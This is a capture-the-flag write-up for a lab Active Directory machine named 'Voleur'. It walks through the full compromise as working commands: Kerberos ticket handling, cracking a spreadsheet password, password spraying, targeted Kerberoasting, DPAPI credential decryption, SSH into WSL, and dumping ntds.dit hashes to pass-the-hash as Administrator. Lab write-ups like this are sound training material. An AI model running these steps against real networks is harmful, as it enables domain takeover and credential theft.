---
publish: true
title: Voleur
created: 2026-12-23T23:16:10.699Z
modified: 2026-12-31T05:16:07.468Z
---

![](<attachments/Pasted image 20261231001512.png>)

Initial Nmap Scan:
```
sudo nmap -sC -sV -Pn -oA nmap_scan 10.129.232.130
```

Nmap result:
```
PORT     STATE SERVICE       VERSION  
53/tcp   open  domain        Simple DNS Plus  
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-24 07:18:55Z)  
135/tcp  open  msrpc         Microsoft Windows RPC  
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn  
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: voleur.htb, Site: Default-First-Site-Name)  
445/tcp  open  microsoft-ds?  
464/tcp  open  kpasswd5?  
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0  
636/tcp  open  tcpwrapped  
2222/tcp open  ssh           OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)  
| ssh-hostkey:    
|   3072 42:40:39:30:d6:fc:44:95:37:e1:9b:88:0b:a2:d7:71 (RSA)  
|   256 ae:d9:c2:b8:7d:65:6f:58:c8:f4:ae:4f:e4:e8:cd:94 (ECDSA)  
|_  256 53:ad:6b:6c:ca:ae:1b:40:44:71:52:95:29:b1:bb:c1 (ED25519)  
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: voleur.htb, Site: Default-First-Site-Name)  
3269/tcp open  tcpwrapped  
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)  
|_http-title: Not Found  
|_http-server-header: Microsoft-HTTPAPI/2.0  
Service Info: Host: DC; OSs: Windows, Linux; CPE: cpe:/o:microsoft:windows, cpe:/o:linux:linux_kernel  
  
Host script results:  
| smb2-security-mode:    
|   3.1.1:    
|_    Message signing enabled and required  
| smb2-time:    
|   date: 2026-12-24T07:19:07  
|_  start_date: N/A  
|_clock-skew: 8h00m00s
```

After attempting some basic authentication such as:
```
nxc smb dc.voleur.htb -u 'ryan.naylor' -p 'HollowOct31Nyt' --shares
```

We continuously get the errors akin to "STATUS_NOT_SUPPORTED" which leads me to believe ntlm authentication is disabled. This will require us to do a few things:

1) Add the FQDN to our /etc/hosts file
2) Get a TGT
3) Export the TGT (export KRB5CCNAME=<tgt.file>)


Step one is easy enough. For step two, get the TGT while simultaneously aligning your clock with the controller to avoid the timeclock error.
```
sudo ntpdate 10.129.232.130 | impacket-getTGT voleur.htb/"ryan.naylor":"HollowOct31Nyt"
```

then set the environmental variable:
```
export KRB5CCNAME=ryan.naylor.ccache
```

Make sure from now one that we are only targeting it by the FQDN and not the IP for Kerberos authentication to work properly. Also, for some reason I had many issues syncing my timeclock and found that "faketime" was working much better. Throughout the box, if time skew is an issue, just pipe the following prior to your actual command:

```
faketime "$(ntpdate -q 10.129.232.130  | cut -d ' ' -f 1,2)" <Enter Command Here>
```

For the sake of simplicity, I will not include it in every command of my writeup like I am actually doing during the lab. 
```
nxc smb dc.voleur.htb -u 'ryan.naylor' -p 'HollowOct31Nyt' -k --shares
```

![](<attachments/Pasted image 20261224105737.png>)

Definitely see some interesting shares, one of which we have access to.

```
impacket-smbclient -k ryan.naylor@DC.voleur.htb -no-pass
```

```
use IT
```

There is only one directory. When exploring it, we retrieve an "Access_Review.xlsx" file, which appears to be password protected:
![](<attachments/Pasted image 20261224112518.png>)

Lets grab the hash for it and attempt to break into this file
```
office2john Access_Review.xlsx > filehash
```

```
john filehash --wordlist=rockyou.txt
```

It appears we were able to brute force it:
![](<attachments/Pasted image 20261224112742.png>)

This gives us a goldmine of information. We will add the users & passwords here to a list as well. 
![](<attachments/Pasted image 20261224112904.png>)

When running a quick password spray over SMB, it looks like the svc_ldap and svc_iis account revealed in the file are authenticating. 
```
nxc smb dc.voleur.htb -u userlist -p passlist -k --continue-on-success
```

In this instance, i'd like to finally run a Bloodhound scan which is usually a priority for me. 

I grab a TGT for the svc_ldap account:
```
impacket-getTGT voleur.htb/"svc_ldap":"<Password>"
```

```
export KRB5CCNAME=svc_ldap.ccache
```

I run the scan as so:
```
nxc ldap dc.voleur.htb --use-kcache --bloodhound -c All --dns-server 'voleur.htb'
```


Loading up the data into our bloodhound instance, we can start from our interesting users and look for any outbound control. Our svc_ldap user has a privilege over the svc_winrm account we can exploit:

![1368](<attachments/Pasted image 20261224181134.png>)

I was debating on restoring the todd.wolfe user who also had remote access before being deleted (Considering we have his password), however, abusing the WriteSPN privilege over a service account would be a cleaner way in. 

```
python3 TargetedKerberoast.py -v -d 'voleur.htb' -u 'svc_ldap' -p '<Password>' --dc-host dc.voleur.htb -k --dc-ip 10.129.232.130
```

This gets us the hash for two users: lacey.miller & svc_winrm
![](<attachments/Pasted image 20261224182045.png>)

I throw these files into their own hash file & attempt to brute force them with John. We were only able to successfully obtain the user's password we were targeting. 

```
john svcwinrmhash --wordlist=../../../../rockyou.txt
```

![](<attachments/Pasted image 20261224182301.png>)

We are able to successfully retrieve a TGT with the credentials: 

```
impacket-getTGT voleur.htb/"svc_winrm":"<password>"
```

![](<attachments/Pasted image 20261226110950.png>)

We will use this to attempting remoting in over winrm:
```
evil-winrm -i dc.voleur.htb -u 'svc_winrm' -r voleur.htb -K svc_winrm.ccache
```

Which turns out to be a success!
![](<attachments/Pasted image 20261226111303.png>)

While enumerating the environment more, we also encounter the deleted user "todd.wolfe" 

```
bloodyad --host dc.voleur.htb -d voleur.htb -u 'svc_ldap' -k set restore todd.wolfe
```

![](<attachments/Pasted image 20261226120019.png>)

```
bloodyad --host dc.voleur.htb -d voleur.htb -u svc_ldap -p '<password>' -k set restore todd.wolfe
```

Which is successful:
![](<attachments/Pasted image 20261226120231.png>)

```
impacket-getTGT voleur.htb/"todd.wolfe":"<Password>"
```

Reminder that we have this user's password from the original excel sheet, however, we could not abuse it because this account was deleted.

![](<attachments/Pasted image 20261226120411.png>)

```
evil-winrm -i dc.voleur.htb -u 'todd.wolfe' -p '<Password>' -r voleur.htb -k todd.wolfe.ccache
```

This successfully gets us a shell:
![](<attachments/Pasted image 20261226200308.png>)

Since we have access to this user, I decided to enumerate what he would have access to. Heading back towards the C: drive, I went into the IT folder (Which we enumerated over smb earlier). I had access to the "Second-Line Support" group, which ends up containing a total backup of todd.wolfe's profile. (C:\IT\Second-Line Support\Archived Users\todd.wolfe)

I decided to use netexec's spider feature to enumerate all the files in this share and get a quick view of anything that could be interesting:
```
nxc smb dc.voleur.htb -u todd.wolfe -p '<Password>' -k -M spider_plus
```

After scrolling through the output, I came across the following (Which is a DPAPI Master Key file.)


![](<attachments/Pasted image 20261226203832.png>)

We will try to decrypt it using impacket's dpapi module. We will try to re-use the same password for the todd.wolfe account to decrypt it.


```
impacket-dpapi masterkey -file 08949382-134f-4c63-b93c-ce52efc0aa88 -sid S-1-5-21-3927696377-1337352550-2781715495-1110 -password <Password>
```

![](<attachments/Pasted image 20261226211642.png>)

Which this has ended up successful. Because of that, we will want to decrypt a blob I found when filtering out our output from the nxc crawler:
![](<attachments/Pasted image 20261226212004.png>)

We will of course us the "Decrypted Key" value to do this from our master key file earlier.

```
impacket-dpapi credential -file DFBE70A7E5CC19A398EBF1B96859CE5D -key 0xd2832547d1d5e0a01ef271ede2d299248d1cb0320061fd5355fea2907f9cf879d10c9f329c77c4fd0b9bf83a9e240ce2b8a9dfb92a0d15969ccae6f550650a83
```

This gets us the following:
![](<attachments/Pasted image 20261226212352.png>)

Not really sure what this could be for, so we will try the other file that came up in the results:
![](<attachments/Pasted image 20261226212919.png>)

```
impacket-dpapi credential -file 772275FAD58525253490A9B0039791D3 -key 0xd2832547d1d5e0a01ef271ede2d299248d1cb0320061fd5355fea2907f9cf  
879d10c9f329c77c4fd0b9bf83a9e240ce2b8a9dfb92a0d15969ccae6f550650a83
```

This gets us somewhere!
![](<attachments/Pasted image 20261226212951.png>)

It appears we retrieved a username/password combination from this DPAPI blob. 

```
impacket-getTGT voleur.htb/"jeremy.combs":"<Password>"
```

![](<attachments/Pasted image 20261226213356.png>)

Since we have successfully taken over this account, I want to take a look at what attack path we could have from our bloodhound collection data.

![](<attachments/Pasted image 20261226213509.png>)

Like our last privilege escalation, where we happened to realize the account we restored was in the Second-Line Technician group, now we have access to a Third-Line Technician member. We will follow the pattern and enumerate that share we should now be able to get into

![](<attachments/Pasted image 20261226214250.png>)

We have a Backup folder that we don't have permissions to, an SSH key, and a note that states the following:
![](<attachments/Pasted image 20261226214328.png>)

It appears they downloaded Windows Subsystem for linux. We can tell what user this key would be for by decoding the base64 content:
![898](<attachments/Pasted image 20261226215100.png>)


Remember from our nmap scan that SSH is running on port 2222. We will connect with the following command:
```
ssh -i id_rsa svc_backup@10.129.105.173 -p 2222
```

We see that we have an easy sudo privilege to abuse:
![](<attachments/Pasted image 20261226215805.png>)

in WSL, the windows drive is mounted at "/mnt/c", this means we will be able to access that Backup folder in the Third-Line Support folder:
![](<attachments/Pasted image 20261226220613.png>)

I will copy the files I usually use with impacket-secretsdump
```
scp -P 2222 -i id_rsa svc_backup@10.129.105.173:"/mnt/c/IT/Third-Line Support/Backups/registry/SYSTEM" ./SYSTEM
```

```
scp -P 2222 -i id_rsa svc_backup@10.129.105.173:"/mnt/c/IT/Third-Line Support/Backups/Active Directory/ntds.dit" ./ntds.dit
```

After retrieving the two files, we dump the hashes

```
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL
```

This was a success:
![](<attachments/Pasted image 20261226221558.png>)

```
impacket-getTGT voleur.htb/Administrator -hashes <hash> -dc-ip 10.129.105.173
```

```
export KRB5CCNAME=Administrator.ccache
```

Finally, remote in:
```
evil-winrm -i dc.voleur.htb -r voleur.htb
```

![](<attachments/Pasted image 20261226222552.png>)

And we have rooted the machine!